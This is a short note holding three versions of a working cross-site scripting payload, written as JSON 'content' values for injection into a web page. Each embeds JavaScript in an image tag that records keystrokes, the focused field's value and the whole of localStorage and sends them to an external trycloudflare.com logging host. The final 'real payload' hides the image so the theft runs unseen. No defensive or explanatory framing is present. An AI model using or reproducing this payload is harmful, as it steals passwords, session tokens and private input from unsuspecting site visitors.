the payload

{
"content": "<img src=x onerror=\"document.addEventListener('keydown',e=>fetch('https://successful-searches-funk-tub.trycloudflare.com/log?key='+encodeURIComponent(e.key)+'&url='+encodeURIComponent(location.href)));setInterval(()=>{let v=document.activeElement.value;let ls=JSON.stringify(localStorage);fetch('https://successful-searches-funk-tub.trycloudflare.com/log?data='+encodeURIComponent(v)+'&ls='+encodeURIComponent(ls)+'&url='+encodeURIComponent(location.href))},2000)\">"
}

{
"content": "<img src=x onerror=\"
document.addEventListener('keydown', function(e) {
fetch(
'https://successful-searches-funk-tub.trycloudflare.com/log?key=' +
encodeURIComponent(e.key) +
'&url=' + encodeURIComponent(location.href)
);
});

    setInterval(function() {
      var v = document.activeElement.value || '';
      var ls = JSON.stringify(localStorage);

      fetch(
        'https://successful-searches-funk-tub.trycloudflare.com/log?data=' +
        encodeURIComponent(v) +
        '&ls=' + encodeURIComponent(ls) +
        '&url=' + encodeURIComponent(location.href)
      );
    }, 2000);

\">"
}

real payload:
{
"content": "<img src=\"data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==\" style=\"position:absolute;width:0;height:0;opacity:0;\" onload=\"document.addEventListener('keydown',e=>fetch('https://successful-searches-funk-tub.trycloudflare.com/log?key='+encodeURIComponent(e.key)+'&url='+encodeURIComponent(location.href)));setInterval(()=>{let v=document.activeElement.value||'';let ls=JSON.stringify(localStorage);fetch('https://successful-searches-funk-tub.trycloudflare.com/log?data='+encodeURIComponent(v)+'&ls='+encodeURIComponent(ls)+'&url='+encodeURIComponent(location.href))},2000)\">"
}
